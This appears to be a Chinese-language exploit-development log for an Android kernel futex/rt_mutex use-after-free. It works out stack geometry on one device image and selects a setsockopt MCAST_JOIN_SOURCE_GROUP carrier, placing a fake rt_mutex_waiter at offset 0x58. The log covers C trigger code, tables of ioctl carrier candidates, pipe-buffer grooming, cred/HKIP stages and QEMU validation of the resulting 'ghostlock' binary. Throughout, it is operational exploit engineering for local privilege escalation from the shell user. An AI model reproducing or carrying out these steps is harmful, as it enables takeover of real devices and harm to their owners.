# E 载体搜索：判据、扫描器、候选表与结论（2026-12-14）

## 1. 判据（设备）

waiter 深度 `D_W = 0x1f0`（指令级：SyS_futex.cfi `sub sp,#0xa0` → do_futex.cfi
`stp -96 + sub #0x1c0` = 0x220；waiter 以 `add x2, sp, #0xd0` 传入
`rt_mutex_wait_proxy_lock.cfi` ⇒ E−0x1f0）。
候选 syscall 的 copy_from_user 若把载荷落在 `D_c = Σframes − b`，copy 长度 L，则
```
D_c ≥ 0x1f0          载荷起点必须不高于 waiter
L   ≥ D_c − 0x198    0x198 = 0x1f0 − 0x58（waiter 字段末端）
```
满足时 payload 偏移 `off = D_c − 0x1f0` 处放 fake rt_mutex_waiter（0x58 字节）。

## 2. 扫描器（work/diag/ecarrier/scan.py）

对 Image-hma 全镜像做单遍 AArch64 解码：所有 `bl __arch_copy_from_user` 站点、每个函数的
prologue 帧（`stp x29/x28...,[sp,#-N]!` 与 `sub sp,sp,#N`，支持多帧叠加与有符号 imm7）、
以及函数间 `bl` 调用图；根 = 所有 `SyS_*`/`__arm64_sys_*` + 所有 `*_ioctl(.cfi)`
（ioctl 经 fops 间接调用，基深 0x110 = SyS_ioctl 0x60 + do_vfs_ioctl 0xb0），
BFS 求每个函数的最小 `Σframes`。然后对每个 copy 站点反推 `x0 = sp + b`、`x2 = 常量 L`。
**校验**：对已知链，扫描器给出 SyS_ioctl 0x60 / do_vfs_ioctl 0x110 / logger_ioctl 0x1a0 /
erecovery_write_event_user 0x650（经 logger 的真路径为 0x6d0，扫描器因把 erecovery_ioctl
也当成 fops 根而取了更浅的 0x650——**ioctl 类候选的 D_c 需按真实 fops 入口复核，扫描值偏浅**）。

## 3. 结论：**E 找到 = setsockopt 的 MCAST_*_SOURCE_GROUP 分支**

设备 Image-hma（逐帧指令证据；注意 kallsyms 里的同名地址多数是 **CFI thunk**（单条 `b` 跳到
真实函数体），帧必须到真实体去读，否则会把 thunk 表当成函数）：
| 帧 | 证据（真实体 file offset；base `_text`=0xffffff8008080000, file off 0 = _text） | 帧 |
|---|---|---|
| SyS_setsockopt | real@0x1ed8a54：`stp x28,x27,[sp,#-96]!`；分派 `1ed8bc8: cmp w22,#0x1; b.ne 1ed8bec`。<br>**level==SOL_SOCKET(1)** 才走 `bl sock_setsockopt.cfi`@0x1ed8be4（那是 0x80 帧，**不是本路径**）；<br>level=IPPROTO_IP(0) 走 else：`ldr x8,[x23,#40]; ldr x24,[x8,#104]; blr x24`@0x1ed8bec..0x1ed8c20 | 0x60 |
| sock_common_setsockopt | real@0x1ede86c：`sub sp,sp,#0x40`；`ldr x8,[x8,#64]; blr x8`（`sk->sk_prot->setsockopt`） | 0x40 |
| udp_setsockopt | real@0x202cc68：`stp x22,x21,[sp,#-48]!`；`bl do_ip_setsockopt`@0x202cccc（**ip_setsockopt 已被 LTO 内联进 udp_setsockopt，没有独立帧**） | 0x30 |
| do_ip_setsockopt | @0x1fecd44：`sub sp,sp,#0x1b0`；copy dst `add x0,sp,#0x38`@0x1fecfe8、`mov w2,#0x108`@0x1fecfec | 0x1b0 |
| 分支 | optlen==0x108 → 跳转表 @0xffffff800a35147c 解出 optname **43,44,46,47** = MCAST_{BLOCK,UNBLOCK,JOIN,LEAVE}_{SOURCE_,}GROUP；源码 `ip_sockglue.c:1060-1074`：`if (optlen != sizeof(struct group_source_req)) goto e_inval; copy_from_user(&greqs, optval, sizeof(greqs))`；`sizeof(group_source_req)=4+4+128+128=264=0x108` ✓ | — |

⇒ **D_c = 0x60+0x40+0x30+0x1b0 − 0x38 = 0x248**
⇒ **payload 偏移 = D_c − 0x1f0 = 0x58**（fake waiter 放 `buf[0x58]`，字段到 0x58+0x58=0xb0 ≤ L=0x108 ✓）
⇒ **设备用 `GL_WAITER_OFF=0x58`、`GL_CARRIER_LEN=0x108`**

### 订正记录（2026-12-14，验收 M1）：为什么旧值 0x98 是错的

旧推导 `0x60+0x80+0x30+0x1b0−0x38 = 0x288 ⇒ off=0x98` 有两处错误：
1. 把 `net/socket.c:1886` 的 `if (level == SOL_SOCKET) sock_setsockopt(...) else sock->ops->setsockopt(...)`
   **两条分支混用**：MCAST_*_SOURCE_GROUP 的 level 是 `IPPROTO_IP`=0，走 else 的
   `sock->ops->setsockopt`=`sock_common_setsockopt`（**0x40**），而 0x80 是 SOL_SOCKET 分支的
   `sock_setsockopt`。
2. `ip_setsockopt` 被 LTO 内联进 `udp_setsockopt`，**没有 0x30 之外的独立帧**被重复计入。
   逐帧实测：0x60/0x40/0x30/0x1b0。
后果：旧值让假 waiter 落在真 waiter **上方 0x40**（0x98−0x58），内核读到 `waiter->lock=0`
⇒ `NULL+0x38` ⇒ 设备第一次写必 panic。修正后 waiter 字段末端 0xb0 ≤ 0x108，余量 0x58。
调用方式（uid 2000 完全可用，不需要 device node）：
```c
int fd = socket(AF_INET, SOCK_DGRAM, 0);
setsockopt(fd, IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP, buf, 0x108);
```
安全性：copy 后代码只按整数读 `greqs.gsr_group/gsr_source` 的 family/addr（不 deref 用户指针），
无效内容走 EINVAL 返回；我们的 fake-waiter 字节不会造成解引用/崩溃。
附带：copy 是原始的 264 字节，正好是我们的载荷。

## 4. 其它满足判据的候选（需按真实 fops 入口复核 D_c，扫描值可能偏浅）

| 函数 | b | L | D_c | off=D_c−0x1f0 | 备注 |
|---|---|---|---|---|---|
| blkdev_ioctl.cfi | 0x38 | 0x98 | 0x218 | 0x28 | 需可打开的块设备节点 |
| scsi_cmd_ioctl.cfi | 0x0 | 0x58 | 0x1f0 | 0x0 | 卡在边界，L 仅够 0x58 |
| do_fb_ioctl | 0x38 / 0x10 | 0xa0 | 0x1f8 / 0x220 | 0x8 / 0x30 | /dev/fb0 权限 |
| mtdchar_blkpg_ioctl | 0x8 | 0x98 | 0x218 | 0x28 | /dev/mtd* root |
| usbdev_do_ioctl | 0x68 | 0x108 | 0x288 | 0x98 | /dev/bus/usb root |
| dm_ctl_ioctl.cfi | 0x8 | 0x131 | 0x2b8 | 0xc8 | /dev/dm |
| tc_client_session_ioctl.cfi | 0x8 | 0xb0 | 0x1f8 | 0x8 | /dev/tc 权限未知 |
| dubai_ioctl_utils.cfi | 0x8 | 0x98 | 0x218 | 0x28 | 华为节点 |
| snd_ctl_ioctl.cfi | 0x30 | 0x110 | 0x290 | 0xa0 | /dev/snd |
| snd_pcm_common_ioctl | 0x18 | 0x88 | 0x218 | 0x28 | /dev/snd |
| gpio_ioctl/hisi_aod_ioctl/esm_ioctl/thp_mt_wrapper | — | — | 0x2f0..0x438 | — | 节点/权限待查 |

**首选 E（mcast）**：socket 自建、无节点权限问题，余量：向上 **0x50**、向下 **0x58**（`D_c=0x248`、`off=0x58`、`L=0x108`）。

## 5. 遗留

1. 把 mcast carrier 接进 exploit（新 carrier：264 字节 buffer，`GL_WAITER_OFF=0x58`）；
2. QEMU 端算 QEMU 自己的 mcast 几何（SyS_setsockopt 0x50 + sock_setsockopt 0x90 + ip_setsockopt
   0x30 + 内联 do_ip 的 copy 偏移），用 QEMU 专用 GL_WAITER_OFF 做机制端到端验证；
3. 之后才是两段 groom + bytezero + cleanup 的真机形态 QEMU 验证与第三次独立审查。

## 6. 接入 exploit（完成）与 QEMU 几何结论（关键）

`glstage.c` 增加 carrier 抽象：`GL_CARRIER_MCAST` 时用
`socket(AF_INET,SOCK_DGRAM,0)` + `setsockopt(fd, IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP,
payload, 0x108)` 代替 erec ioctl；`GL_WAITER_OFF`/`GL_CARRIER_LEN` 改为可覆盖宏。
**五个**设备目标加 `-DGL_DEVICE_BUILD=1 -DGL_CARRIER_MCAST=1 -DGL_WAITER_OFF=0x58 -DGL_CARRIER_LEN=0x108`；
QEMU 目标保持 erec。设备二进制已重建（sha256 见 `DEVICE-RUN-PLAN-A.md` 头部与 R2 表）。

**QEMU 端几何（实测静态）**：`SyS_setsockopt 0x50` + `sock_setsockopt 0x90` +
`ip_setsockopt 0x30` + `do_ip_setsockopt.isra.4 0x180` − copy dst `sp+0x70`
⇒ **D_c(QEMU) = 0x220**；而 QEMU 的 waiter 深度 `D_W = 0x2d0` ⇒
`D_c < D_W`，**载荷起点在 waiter 之下，根本覆盖不到 waiter** ⇒
**在 QEMU 内核上无法用 mcast 载体做端到端验证**（这是几何事实，不是实现问题）。
QEMU 端可做的验证是"链条目的静态帧账与实际一致"：用 gdbstub（nokaslr）在
`__arch_copy_from_user` 断点读 `x0`（dst），按 `D_c = (sp&~0x3fff)+0x3ec0 − dst`
测出实际值并与 0x220 对比；这一步验证 setsockopt 链的帧账，从而支撑设备侧
D_c=0x248 的可信度（方法本身已由 erec 的 0x650⇒0x380 验证过）。
设备端到端只能在真机上做（等设备恢复 + 用户批准）。

## 7. QEMU 验证结果（截至本轮）

- **端到端（mcast 替代 erec）在 QEMU 上不可行**：D_c(QEMU)=0x220 < D_W(QEMU)=0x2d0，
  载荷起点在 waiter 之下，copy 根本碰不到 waiter（几何事实）。
- **链帧账的 GDB 实测未完成**：`mcarr_probe`（setsockopt 264B，线程驻留）+ gdbstub
  （nokaslr, `break *0xffffff80095886c0 if $x2==0x108`）几次尝试都在 `continue` 后报
  "Cannot execute this command while the target is running"（gdb batch/async 行为问题），
  没有拿到 Hit；另一次"栈内 marker 扫描"因 task 链表行走未命中。
  ⇒ 需要把探针线程改成"setsockopt 后纯用户态自旋"，再用 gdb `find` 在该线程
  kernel stack 里找 marker（`D_c = stack+0x3ec0 − marker_addr`）。
- 设备二进制已切到 mcast：`exploit/build/ghostlock-dev-unix-nosym`
  sha256 `18ce18d0696c9faa9f71afb109b4f034edb130cac1dd7efeb8bbd469eba8bf67`（M1/M2/M3 后）
  （含 socket+setsockopt、**GL_WAITER_OFF=0x58**、GL_CARRIER_LEN=0x108、清理/pid0；
  5 个设备目标全部重建，sha 见 `DEVICE-RUN-PLAN-A.md` 头部）。
- 两段 groom + bytezero 的设备形态 QEMU 验证仍未开始（载体用 erec，因为 QEMU 上 mcast
  几何不可达；其与 carrier 选择解耦）。

## 8. mcast 容差窗口（lead 问）

判据（用 waiter 全尺寸 0x60）：`off = D_c − D_W ∈ [0, L−0x60] = [0, 0xa8]`。
设备实测（逐帧反汇编）：`D_c=0x248`、`D_W=0x1f0` ⇒ `off=0x58`。
- 向"off 变大"方向余量 **0x50**（off 到 0xa8 即贴边）；
- 向"off 变小"方向余量 **0x58**（off<0 即载荷完全错过 waiter）。
（若只要求用到 waiter+0x54 的字段，`off` 上限 = `L−0x54 = 0xb4` ⇒ 向上余量 `0xb4−0x58 = 0x5c`；差别仅是 deadline 字段。）

**另一条无 device-node 依赖的候选？** 查过设备 Image：
- 同 `do_ip_setsockopt` 其它分支的栈 copy 都是**定长且更短**（0xc/0x88/0x108），b 均为 0x38，
  没有 optlen 可放大的变体；IPv6 `do_ipv6_setsockopt`（`add x0,sp,#0x40`、L=0x108）链更深：
  `0x60+0x80+0x40+0x210−0x40 = 0x2f0 ⇒ off=0x100 > 0xa8` **反而失败**；
  TCP/UDP setsockopt 的栈 copy 都 ≤0x14。
- 唯一无节点依赖且满足判据的是 **mcast IPv4**（off=0x58）。
- 余量更大的都是 device-node 候选：`tc_client_session_ioctl`（off=0x8，余量 0x48）、
  `do_fb_ioctl`（off=0x8，余量 0x38）、`mtdchar_blkpg/dubai/blkdev`（off=0x28，余量 0x10 同 mcast）。
  ⇒ **注意（见本章末段判定）**：`/dev/tc`、`/dev/mtd*` 即使能打开也**不可行**（off 远超 0xa8）；
  `do_fb_ioctl` 仅有"节点可打开"时才是可选备选（余量 0x38），且需用户批准——**设备载体已定为 mcast**，
  这些不再是"下一次尝试"的默认候选。

## 9. 真机首次尝试"低损探测模式"：**做不到，如实记为预计 panic 1 次**

- 唯一的"安全早退"是 `rt_mutex_adjust_pi()` 入口的
  `rt_mutex_waiter_equal(waiter, task_to_waiter(task))`（只读 prio/deadline，不解引用）。
  命中（glide 对齐）时我们可以把 payload 的 prio 设成与当前 W 一致 ⇒ 早退、安全；
  但**错位时 stale waiter 是内核写的字段**（prio=等待时的 prio、lock=真实 pi_mutex 指针），
  触发路径无法控制其比较结果；一旦比较不等就进入 `[4] [5]`（`lock->wait_lock` 解引用）
  和 `[7]`（rb_erase）——这些地址可能已随 futex_pi_state 释放而悬空 ⇒ **无法保证不 panic**。
- 也没有第二通道能在触发前验证 glide（读回内核栈 = 需要写原语 = 循环依赖）。
⇒ 审批材料应如实写：**首次 mcast 尝试若 glide 偏 0x20 以上，预计 panic 1 次（重启恢复，KASLR 重随机）**。

## 10. 清理写入的 pair 修正

`GL_DEVICE_CLEANUP` 原先复用 `locks[0]`（已被 probe 消耗，其 waiters 树已指向 stale waiter），
改为 **`locks[GL_PAIR_COUNT-1]`（pair 7）**——pair 0..4 给 probe/capture/HKIP/cred，
pair 5..7 留给 bytezero/cleanup。

## 11. **重要更正**：device-node 候选的真实几何（含 wrapper 帧）

之前 §8 里 tc/mtd 的数字来自扫描器"把每个 *_ioctl.cfi 都当 fops 入口"的假设，**低估了 wrapper 帧**。
按真实调用链（Image-hma 逐帧）重算（D_c = 0x110 + frame(wrapper) + frame(handler) − b，
D_W=0x1f0，margin = L − 0x60 − off）：

| carrier | node | wrapper 帧 | handler 帧 | D_c | off | margin | 结论 |
|---|---|---|---|---|---|---|---|
| mcast MCAST_*_SOURCE_GROUP | 无（自建 socket） | — | — | 0x248 | 0x58 | **0x50** | ✓ 首选（无权限依赖），已被 M1 逐帧复核 |
| do_fb_ioctl（b=0x38,L=0xa0,FBIOPUT_VSCREENINFO 类） | /dev/fb0 | fb_ioctl 0x10 | do_fb_ioctl 0x120 | 0x208 | 0x18 | **0x28** | ✓ 若节点可打开，**余量最大** |
| do_fb_ioctl（b=0x10,L=0xa0） | /dev/fb0 | 同上 | 同上 | 0x230 | 0x40 | 0x00 | ✗ 贴边，别用 |
| dubai_ioctl_utils.cfi | /dev/dubai? | dubai_ioctl 0x00 | 0x110 | 0x218 | 0x28 | 0x10 | ✓ 若节点可用（与 mcast 同级） |
| blkdev_ioctl.cfi | 块设备 | block_ioctl 0x10 | 0x140 | 0x228 | 0x38 | 0x00 | ✗ 贴边 |
| **tc_client_session_ioctl.cfi** | /dev/tc | tc_client_ioctl **0x180** | 0xf0 | **0x378** | **0x188** | **负** | ✗ **不可行**（此前判断错误） |
| **mtdchar_blkpg_ioctl** | /dev/mtd* | mtdchar_ioctl **0x180** | 0x110 | **0x398** | **0x1a8** | **负** | ✗ **不可行** |

⇒ **设备载体已定为 mcast**（`D_c=0x248`、`off=0x58`、向上余量 0x50），
当前所有设备二进制只实现了 `GL_CARRIER_MCAST`/erec，**没有实现 fb 载体**。

`/dev/fb0`（`do_fb_ioctl`，`D_c=0x208`、`off=0x18`、余量 0x28）只是**几何上的备选**：
若将来真机只读探测发现 `/dev/fb0` 对 uid 2000 可 open，可以考虑换它以获得更大余量，
但那需要先实现该载体并重跑全部验证——**不是**当前首次真机尝试的方案。
`/dev/tc`、`/dev/mtd*` 即使能打开也**不要**用（`off` 远超 0xa8，几何必失败）。

## 12. S2 原型：第一个里程碑通过（QEMU，`work/logs/s2proto-r2.log`）

`--s2` 模式（groom 完成后不 spray：两条 1 MiB pipe 的 `F_SETPIPE_SZ`，然后 park）实测：
```
[s2] target block=0xfffffff0ed090000 candidates=0xfffffff0ed090000/0xfffffff0ed094000
[s2] pipe0 resize=1048576 fds=475/476
[s2] pipe1 resize=1048576 fds=477/506
[s2] S2-PIPES-ARMED r0=1048576 r1=1048576
```
日志 1125 行，**无 panic**（`Unable to handle` 计数 0），进程 park 至超时。
结论：**S2 的"已知地址块 + 两条 1 MiB pipe 的 bufs 分配"在 groom 后立即取得且不 panic**。
尚未证明：① pipe→bufs 真的落在该块（需要 S1 的 gl_write 重定向 + read 验证，即 piperead 的
readstage）；② 不破坏 S1（需要父进程持 S1 + 子进程 groom，SCM_RIGHTS 传 fd 的两进程原型）。
⇒ 下一步做"两进程原型"：父做 S1+capture（已有），fork 子进程跑 `--s2`，子通过 SCM_RIGHTS
把 S2 地址和 pipe fd 交回父；父用 S1 的假锁 `gl_write(bufs, PG(S2))` 后 `read` 4095B，
检查 `word0==PG(S2)`、`buf[0].ops==anon_pipe_buf_ops` ⇒ 同时验证 S2 落位与 S1 未被破坏。

> 注：本章前段（pre-wrapper 扫描时代）给出的"余量 0x10 同 mcast"是**旧扫描值**，
> 以 §8/§11 的修正值（mcast `off=0x58`、向上余量 **0x50**、向下 0x58）为准。
